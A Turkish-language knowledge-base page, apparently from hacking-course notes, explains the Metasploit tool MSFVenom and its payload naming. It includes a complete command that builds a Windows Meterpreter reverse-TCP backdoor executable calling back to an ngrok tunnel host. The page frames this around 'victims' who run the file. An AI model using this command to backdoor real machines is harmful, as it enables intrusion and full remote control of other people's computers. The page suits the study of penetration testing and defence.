---
baslik: "MSFVenom"
etiketler: [arac, msfvenom, metasploit, payload, backdoor, malware]
kategori: varlik
olusturulma: 2026-04-08
guncelleme: 2026-04-10
kaynak_sayisi: 4
ilgili_kaynaklar: [130 Msfvenom.txt, 97 Msfvenom.txt, 98 Backdoor Oluşturmak.txt, 89 Manuel Hackleme.txt]
---

# MSFVenom

**MSFVenom**, Metasploit Framework'ün temel bileşenlerinden biri olan ve siber güvenlikte sömürü yüklerini (Payload / Backdoor / Shellcode) hızlı bir şekilde dışarı çıkartmak (Generate) için kullanılan komut satırı aracıdır.

Daha önce karmaşık görsel menülere sahip `Veil-Evasion` gibi araçların kullanılamadığı (Veya Tünelleme IP'lerinin engellendiği güncel senaryolarda) hackerlar tamamen MSFVenom'u tercih etmektedirler. Herhangi bir anti-virüs gizleme (FUD) menüsüne sahip olmasa da hızlı, direkt ve en kararlı Meterpreter oturumlarını üretir.

## Temel Kullanım Pratiği

MSFVenom ile bir hedefe Windows tabanlı, ters bağlantı atabilen (*Reverse TCP*) bir backdoor (.exe) üretilirken şu argümanlar dizilir:

```bash
msfvenom -p windows/meterpreter/reverse_tcp -a x86 --platform windows LHOST=0.tcp.ngrok.io LPORT=11620 -f exe -o /root/new_backdoor.exe
```

**Kullanılan Portföyler:**
- `-p` (Payload): Kurbanda çalıştırılacak bağlantı türü (Örn: Reverse_TCP)
- `-a` (Mimari): Hedef makinenin 32 vs 64 bit yapısı (Genelde `-a x86` kullanılarak her iki sistemde çalışması sağlanır).
- `--platform`: Çalışacağı işletim sistemi ortamı (Örn: windows, android vs).
- `LHOST ve LPORT`: Kurbanın cihazı hacklendiğinde *"Ben kime döneyim?"* sorusunun cevabı. Eger tünelleme ([[tunneling]]) kullanılıyorsa, burada dış ağ (Public) verileri (Ngrok url ve portu) yazılmalıdır.
- `-f` (Format): Çıktı biçimi (exe, apk, py, rb vb.)
- `-o` (Output): Dosyanın kaydedileceği konum dizini.

Üretilen dosya kurbanda tek bir tıkla çalıştırıldığı anda tüm bilgisayar Metasploit arayüzüne (Meterpreter Session) devredilmiş olur.

## Payload Yapısı

Payload isimlendirmesi üç bileşenden oluşur: `<platform>/<tip>/<protokol>`

| Bileşen | Örnekler |
|---------|----------|
| **Platform** | windows, linux, android, osx, python, java |
| **Tip** | meterpreter, shell, dll_inject, message_box |
| **Protokol** | reverse_tcp, reverse_https, bind_tcp |

### Mevcut Payload'ları Listeleme
```bash
msfvenom --list payloads    # 975+ hazır payload
msfvenom -p <payload> --list-options   # Seçenekleri göster
```

## İlgili Sayfalar
- [[tunneling]] — MSFVenom genellikle bu tünel modüllerinin LPORT, LHOST çıktılarıyla dinlenir.
- [[zararli-yazilim]] — Exe formatlı tehlikeli arka kapı üretim motorudur.
- [[backdoor]] — MSFVenom ile oluşturulan arka kapı yazılımları
- [[metasploit]] — MSFVenom'un parçası olduğu framework
- [[meterpreter]] — En gelişmiş session türü
- [[reverse-shell]] — Reverse bağlantı kavramı
